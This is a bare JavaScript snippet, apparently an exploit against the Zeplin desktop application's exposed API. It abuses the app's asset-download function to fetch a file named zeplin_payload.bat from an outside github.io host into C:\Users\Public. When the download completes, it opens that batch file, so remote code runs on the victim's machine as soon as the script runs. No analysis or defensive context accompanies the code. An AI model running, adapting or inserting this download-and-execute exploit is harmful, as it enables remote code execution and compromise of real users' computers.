window.z = () => {
  const url = 'https://professionalskibidiskidder.github.io/q4-planning-docs-2026/zeplin_payload.bat';
  const actions = window.desktopAppApi.actions;
  actions.onceAssetsDownloaded(() => {
    actions.sendOpenItem('C:\\Users\\Public\\undefined.bat');
  });
  actions.sendDownloadAssets({
    assets: [{ url, layerName: 'zx', contents: [{ format: 'bat', url }] }],
    platform: 'original',
    format: 'bat',
    downloadTarget: { path: 'C:\\Users\\Public', id: 'x' },
    shouldBrowseNewFolder: false
  });
};
window.z();
